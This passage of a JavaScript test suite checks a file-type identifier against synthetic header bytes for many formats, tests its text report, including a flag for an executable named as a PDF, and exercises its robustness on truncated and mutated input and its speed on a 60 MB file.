  const sz = new Uint8Array(32); sz.set(hex('377abcaf271c0004')); sz.set(le32(crc32(sz.subarray(12, 32))), 8); T('7-Zip (start header CRC)', sz, 'sevenzip');
  T('RAR5', cat(enc('Rar!\x1a\x07\x01\x00'), new Uint8Array(16)), 'rar');
  T('lz4 frame', hex('04224d1864407000000000'), 'lz4');
  const cab = new Uint8Array(44); cab.set(enc('MSCF')); cab.set(le32(44), 8); cab[24] = 3; cab[25] = 1; T('CAB', cab, 'cab');
  T('cpio newc', enc('070701000000000000000000000000000000000000000000'), 'cpio');
  T('Debian package', cat(enc('!<arch>\ndebian-binary   0           0     0     100644  4         `\n2.0\n')), 'deb');
  T('RPM', cat(hex('edabeedb0300'), new Uint8Array(100)), 'rpm');
  T('SQLite', cat(enc('SQLite format 3\0'), hex('1000'), new Uint8Array(100)), 'sqlite');
  T('PNG', PNG, 'png');
  T('JPEG', JPEG, 'jpeg');
  T('GIF', cat(enc('GIF89a'), hex('0100010000000000'), hex('3b')), 'gif');
  const bmp = new Uint8Array(70); bmp.set(enc('BM')); bmp.set(le32(70), 2); bmp.set(le32(54), 10); bmp.set(le32(40), 14); bmp.set(le32(2), 18); bmp.set(le32(2), 22); bmp.set(le16(1), 26); bmp.set(le16(24), 28);
  T('BMP', bmp, 'bmp');
  T('BM text is not BMP', enc('BM is a text file, really, no bitmap here\n'), 'text');
  const tif = cat(hex('49492a0008000000'), hex('0100'), hex('0001030001000000010000000000'), new Uint8Array(8)); T('TIFF', tif, 'tiff');
  const ico = new Uint8Array(22 + 40); ico.set(hex('0000010001001010000001002000')); ico.set(le32(40), 14); ico.set(le32(22), 18); ico.set(le32(40), 22); T('ICO', ico, 'ico');
  T('WAV', cat(enc('RIFF'), Uint8Array.from(le32(28)), enc('WAVEfmt '), Uint8Array.from(le32(16)), hex('01000100401f0000803e000002001000')), 'wav');
  T('AVI', cat(enc('RIFF'), Uint8Array.from(le32(4)), enc('AVI ')), 'avi');
  T('WebP', cat(enc('RIFF'), Uint8Array.from(le32(12)), enc('WEBPVP8 '), new Uint8Array(4)), 'webp');
  T('MP3 without ID3 (two frames)', cat(MP3_FRAME, MP3_FRAME, MP3_FRAME), 'mp3');
  T('MP3 with ID3', cat(hex('49443303000000000000'), MP3_FRAME, MP3_FRAME), 'mp3');
  ok('lone 0xFFFB frame header is not MP3', id(cat(hex('fffb9064'), new Uint8Array(40).fill(7)), '').id !== 'mp3');
  T('FLAC', cat(enc('fLaC'), hex('00000022'), new Uint8Array(34)), 'flac');
  T('Ogg Opus', cat(enc('OggS'), hex('0002000000000000000000000000000000000000000001'), hex('13'), enc('OpusHead'), new Uint8Array(11)), 'opus');
  T('MIDI', cat(enc('MThd'), hex('00000006000000010060')), 'midi');
  T('MP4', cat(hex('00000018'), enc('ftypisom'), hex('00000200'), enc('isomiso2')), 'mp4');
  T('HEIC', cat(hex('00000018'), enc('ftypheic'), hex('00000000'), enc('mif1heic')), 'heif');
  T('QuickTime', cat(hex('00000014'), enc('ftypqt  '), hex('00000200'), enc('qt  ')), 'mov');
  T('WebM', cat(hex('1a45dfa39f4286810142f7810142f2810442f381084282847765626d'), new Uint8Array(8)), 'webm');
  T('FLV', cat(enc('FLV'), hex('010500000009')), 'flv');
  T('EVTX', cat(enc('ElfFile\0'), new Uint8Array(120)), 'evtx');
  T('LNK', cat(hex('4c0000000114020000000000c000000000000046'), new Uint8Array(56)), 'lnk');
  T('registry hive', cat(enc('regf'), new Uint8Array(16), Uint8Array.from(le32(1)), Uint8Array.from(le32(5)), new Uint8Array(100)), 'regf');
  T('minidump', cat(enc('MDMP'), hex('93a7'), new Uint8Array(30)), 'minidump');
  T('JKS', cat(hex('feedfeed0000000200000001'), new Uint8Array(20)), 'jks');
  T('LUKS', cat(hex('4c554b53babe0001'), new Uint8Array(200)), 'luks');
  T('OpenSSL salted', cat(enc('Salted__'), new Uint8Array(24)), 'openssl_enc');
  T('TrueType font', cat(hex('00010000000c008000030040'), enc('cmap'), new Uint8Array(200)), 'ttf');
  const woff = cat(enc('wOFF'), hex('00010000'), Uint8Array.from(be32(44)), new Uint8Array(32)); T('WOFF', woff, 'woff');
  T('Java serialization', hex('aced00057400056869686968'), 'java_ser');
  T('Python pickle', cat(hex('8004950b000000000000007d94'), enc('.')), 'pickle');
  T('NumPy', cat(hex('934e554d5059010076007b'), new Uint8Array(20)), 'npy');
  T('HDF5', cat(hex('894844460d0a1a0a'), new Uint8Array(40)), 'hdf5');
  T('bplist', cat(enc('bplist00'), new Uint8Array(40)), 'bplist');
  T('torrent', enc('d8:announce30:http://tracker.invalid/announce4:infod4:name1:aee'), 'torrent');
  T('X.509 DER certificate', hex('308201793082011fa00302010202142e3088bdcb528e64216161c9d067c16f4c93d6b4300a06082a8648ce3d04030230123110300e06035504030c0766697874757265301e170d3236313230393138303130385a170d3236313231303138303130385a30123110300e06035504030c07666978747572653059301306072a8648ce3d020106082a8648ce3d030107034200042c420e160a1bb2051c543a71806cf2a95f8810e8e221d143216da989d674cb0e3fbc1bb0d8c6b3558cf63a2c8d710a40ea743d155d4aeb54905ba1b80fa33f9ca3533051301d0603551d0e0416041472869e9f32c52c1a9fa66fdfb5debcd1bf6567f1301f0603551d2304183016801472869e9f32c52c1a9fa66fdfb5debcd1bf6567f1300f0603551d130101ff040530030101ff300a06082a8648ce3d04030203480030450220241d956536fba7d315339c2dafe5a4d1ecbed2289101f8e13835d0279d909025022100d9efd4c3d896e096285c53125041d23a83ee2478931836d2d45c41ec3c9c3e8b'), 'x509_der');
  const iso = new Uint8Array(0x8800); iso[0x8000] = 1; iso.set(enc('CD001'), 0x8001); T('ISO 9660', iso, 'iso');
  const mbr = new Uint8Array(512); mbr[0] = 0xeb; mbr[446] = 0x80; mbr[450] = 0x07; mbr[510] = 0x55; mbr[511] = 0xaa; T('MBR with NTFS partition', mbr, 'mbr');
  const fatfs = new Uint8Array(512); fatfs.set([0xeb, 0x3c, 0x90]); fatfs.set(le16(512), 11); fatfs.set(enc('FAT16   '), 54); fatfs[510] = 0x55; fatfs[511] = 0xaa; T('FAT16 boot sector', fatfs, 'fat');
  const dmg = new Uint8Array(2048); dmg.set(enc('koly'), 1536); dmg.set(be32(4), 1540); dmg.set(be32(512), 1544); T('DMG trailer', dmg, 'dmg');
  T('squashfs', cat(enc('hsqs'), new Uint8Array(24), hex('04000000'), new Uint8Array(64)), 'squashfs');
  const ui = new Uint8Array(64 + 4); ui.set(be32(0x27051956)); ui.set(be32(4), 12); ui[28] = 5; ui[29] = 2; ui[30] = 2; ui.set(enc('Linux'), 32); ui.set(be32(crc32(ui.subarray(0, 64))), 4);
  T('U-Boot uImage (header CRC)', ui, 'uimage');
  const coff = new Uint8Array(20 + 40 + 16); coff.set(le16(0x8664)); coff.set(le16(1), 2); coff.set(enc('.text'), 20); coff.set(le32(16), 20 + 16); coff.set(le32(60), 20 + 20); T('COFF object', coff, 'coff');
}

// ---------------------------------------------------------------------------
// Report, robustness, performance
// ---------------------------------------------------------------------------
{
  const pe = makePE();
  const hexIn = Buffer.from(pe).toString('hex');
  const rep = identifyFileReport(hexIn, 'invoice.pdf');
  ok('report title + rule', rep.startsWith('File Type Identification\n' + '='.repeat(60)), rep.slice(0, 80));
  ok('report type line', /Type:\s+PE32\+ executable/.test(rep));
  ok('report mismatch line', /\[HIGH\] File name says \.pdf/.test(rep));
  const b64 = identifyFileReport('data:application/octet-stream;base64,' + Buffer.from(PNG).toString('base64'));
  ok('report accepts data URL', /PNG image/.test(b64));
  ok('report error on empty input', identifyFileReport('').startsWith('Error: '));
  const many = identifyFileReport(Buffer.from(makeZip(Array.from({ length: 300 }, (_, i) => ({ name: `n${i}.txt`, data: '' })))).toString('base64'));
  ok('report lists every entry', /Entries \(300\)/.test(many) && /n299\.txt/.test(many));
  // never throws on garbage, truncations and odd inputs
  let threw = 0;
  const samples = [PNG, JPEG, makePE(), makeZip([{ name: 'a', data: 'b' }]), makeOle([['WordDocument', 2]]), gzipSync(makePE()), makeTar('x', enc('y'))];
  let s = 99;
  for (const smp of samples) {
    for (let cut = 0; cut < smp.length; cut += Math.max(1, Math.floor(smp.length / 37))) {
      try { identifyFile(smp.subarray(0, cut), 'x'); } catch { threw++; }
      const mut = smp.slice();
      for (let k = 0; k < 8; k++) { s = (Math.imul(s, 1103515245) + 12345) >>> 0; mut[s % mut.length] ^= (s >>> 16) & 0xff; }
      try { identifyFile(mut, 'y'); } catch { threw++; }
    }
  }
  try { identifyFile(null); identifyFile(undefined, undefined); identifyFile([1, 2, 3], 5); } catch { threw++; }
  eq('never throws on truncated / mutated / odd input', threw, 0);
  // 60 MB of pseudo-random data with a PE in the middle
  const big = new Uint8Array(60 * 1024 * 1024);
  let x = 7;
  for (let i = 0; i < big.length; i += 4) { x = (Math.imul(x, 1664525) + 1013904223) >>> 0; big[i] = x; big[i + 1] = x >>> 8; big[i + 2] = x >>> 16; big[i + 3] = x >>> 24; }
  big.set(makePE(), 20000000);
  const t0 = performance.now();
  const rb = identifyFile(big, 'big.bin');
  const dt = performance.now() - t0;
  // generous bound: the suite also runs on loaded CI machines
  ok(`60 MB file identified quickly (${dt.toFixed(0)} ms)`, dt < 8000);
  ok('60 MB file: embedded PE found at its offset', rb.secondary.some((f) => f.offset === 20000000 && /PE32\+/.test(f.type)), JSON.stringify(rb.secondary));
}

console.log(`\n${'='.repeat(60)}`);
console.log(`fileIdentify.test.mjs: ${pass} passed, ${fail} failed`);
await server.close();
process.exit(fail === 0 ? 0 : 1);
